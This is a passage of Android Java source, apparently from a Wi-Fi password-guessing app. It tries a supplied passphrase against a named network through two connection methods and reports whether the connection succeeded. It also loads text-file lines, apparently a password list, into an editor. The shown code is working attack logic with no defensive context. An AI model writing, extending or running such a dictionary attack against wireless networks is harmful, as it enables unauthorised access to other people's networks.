                            String cur = wi.getSSID() != null ? wi.getSSID().replace("\"", "") : "";
                            if (cur.equals(ssid)) { connected = true; break; }
                        }
                    }
                } catch (Exception ignored) {}

                try {
                    @SuppressWarnings("deprecation")
                    NetworkInfo ni = connManager.getNetworkInfo(ConnectivityManager.TYPE_WIFI);
                    if (ni != null && ni.isConnected()) {
                        android.net.wifi.WifiInfo wi = wifiManager.getConnectionInfo();
                        if (wi != null && wi.getSSID() != null) {
                            String cur = wi.getSSID().replace("\"", "");
                            if (cur.equals(ssid)) { connected = true; break; }
                        }
                    }
                } catch (Exception ignored) {}
            }

            final boolean result = connected;
            wifiManager.removeNetwork(netId);
            wifiManager.reconnect();
            handler.post(() -> cb.onResult(result));
        }).start();
    }

    @SuppressWarnings("NewApi")
    private void trySpecifier(String ssid, String pass, PassCB cb) {
        if (Build.VERSION.SDK_INT < 29) return;
        if (activeCallback != null) { try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception e) {} activeCallback = null; }

        WifiNetworkSpecifier spec = new WifiNetworkSpecifier.Builder().setSsid(ssid).setWpa2Passphrase(pass).build();
        NetworkRequest req = new NetworkRequest.Builder().addTransportType(NetworkCapabilities.TRANSPORT_WIFI).setNetworkSpecifier(spec).build();

        final boolean[] done = {false};
        activeCallback = new ConnectivityManager.NetworkCallback() {
            @Override public void onAvailable(Network n) {
                if (done[0]) return; done[0] = true;
                try { connManager.unregisterNetworkCallback(this); } catch (Exception e) {}
                activeCallback = null; cb.onResult(true);
            }
            @Override public void onUnavailable() {
                if (done[0]) return; done[0] = true;
                try { connManager.unregisterNetworkCallback(this); } catch (Exception e) {}
                activeCallback = null; cb.onResult(false);
            }
        };

        try { connManager.requestNetwork(req, activeCallback); }
        catch (Exception e) { cb.onResult(false); return; }

        handler.postDelayed(() -> {
            if (!done[0]) { done[0] = true; try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception e) {} activeCallback = null; cb.onResult(false); }
        }, 4000);
    }

    // ═══════════════════════════════════════════════════════════
    //  FILE PICKER
    // ═══════════════════════════════════════════════════════════

    private void pickFile() {
        Intent intent = new Intent(Intent.ACTION_OPEN_DOCUMENT);
        intent.addCategory(Intent.CATEGORY_OPENABLE);
        intent.setType("text/*");
        try { startActivityForResult(intent, FILE_PICK); }
        catch (Exception e) { startActivityForResult(new Intent(Intent.ACTION_GET_CONTENT).setType("*/*"), FILE_PICK); }
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        if (req == FILE_PICK && res == RESULT_OK && data != null && data.getData() != null)
            loadFileToEditor(data.getData());
    }

    private void loadFileToEditor(Uri uri) {
        try {
            InputStream is = getContentResolver().openInputStream(uri);
            BufferedReader reader = new BufferedReader(new InputStreamReader(is));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) { line = line.trim(); if (!line.isEmpty()) { if (sb.length() > 0) sb.append("\n"); sb.append(line); } }
            reader.close();
            String current = editorField.getText().toString();
            if (!current.trim().isEmpty() && !current.endsWith("\n")) current += "\n";
            editorField.setText(current + sb.toString());
            editorField.setSelection(editorField.getText().length());
            updateLineCount();
            String name = "file";
            try (Cursor c = getContentResolver().query(uri, null, null, null, null)) {
                if (c != null && c.moveToFirst()) { int i = c.getColumnIndex(OpenableColumns.DISPLAY_NAME); if (i >= 0) name = c.getString(i); }
            }
            Toast.makeText(this, "تم: " + name, Toast.LENGTH_SHORT).show();
        } catch (Exception e) { Toast.makeText(this, "خطأ في الملف", Toast.LENGTH_SHORT).show(); }
    }

    // ═══════════════════════════════════════════════════════════
    //  HELPERS
    // ═══════════════════════════════════════════════════════════

    private String sigBars(int l) { StringBuilder s = new StringBuilder(); for (int i = 0; i < 4; i++) s.append(i < l ? "█" : "░"); return s.toString(); }
    private int sigColor(int l) { return l >= 4 ? GREEN : l >= 3 ? ACCENT : l >= 2 ? ORANGE : RED; }
    private String getSec(ScanResult r) { String c = r.capabilities; return c.contains("WPA3") ? "WPA3" : c.contains("WPA2") ? "WPA2" : c.contains("WPA") ? "WPA" : c.contains("WEP") ? "WEP" : "Open"; }

    private TextView label(String t, int sp, int c, boolean b) { TextView v = new TextView(this); v.setText(t); v.setTextSize(TypedValue.COMPLEX_UNIT_SP, sp); v.setTextColor(c); if (b) v.setTypeface(Typeface.DEFAULT_BOLD); return v; }
    private TextView chipBtn(String t, int tc, int bg) { TextView b = label(t, 12, tc, true); b.setPadding(dp(14), dp(6), dp(14), dp(6)); b.setBackground(pill(bg, dp(12))); b.setGravity(Gravity.CENTER); return b; }
    private LinearLayout hStack() { LinearLayout l = new LinearLayout(this); l.setOrientation(LinearLayout.HORIZONTAL); return l; }
    private View makeDivider() { View v = new View(this); v.setBackgroundColor(DIVIDER); return v; }
    private GradientDrawable roundRect(int c, int r) { GradientDrawable d = new GradientDrawable(); d.setShape(GradientDrawable.RECTANGLE); d.setColor(c); d.setCornerRadius(r); return d; }
    private GradientDrawable pill(int c, int r) { return roundRect(c, r); }
    private int dp(int v) { return (int) TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v, getResources().getDisplayMetrics()); }
    private int match() { return ViewGroup.LayoutParams.MATCH_PARENT; }
    private int wrap() { return ViewGroup.LayoutParams.WRAP_CONTENT; }
    private LinearLayout.LayoutParams matchWrap() { return new LinearLayout.LayoutParams(match(), wrap()); }
    private LinearLayout.LayoutParams wrapWrap() { return new LinearLayout.LayoutParams(wrap(), wrap()); }
    private LinearLayout.LayoutParams lp(int w, int h) { return new LinearLayout.LayoutParams(w, h); }

    @Override protected void onDestroy() { super.onDestroy(); stopRequested = true; if (activeCallback != null) try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception e) {} }
}
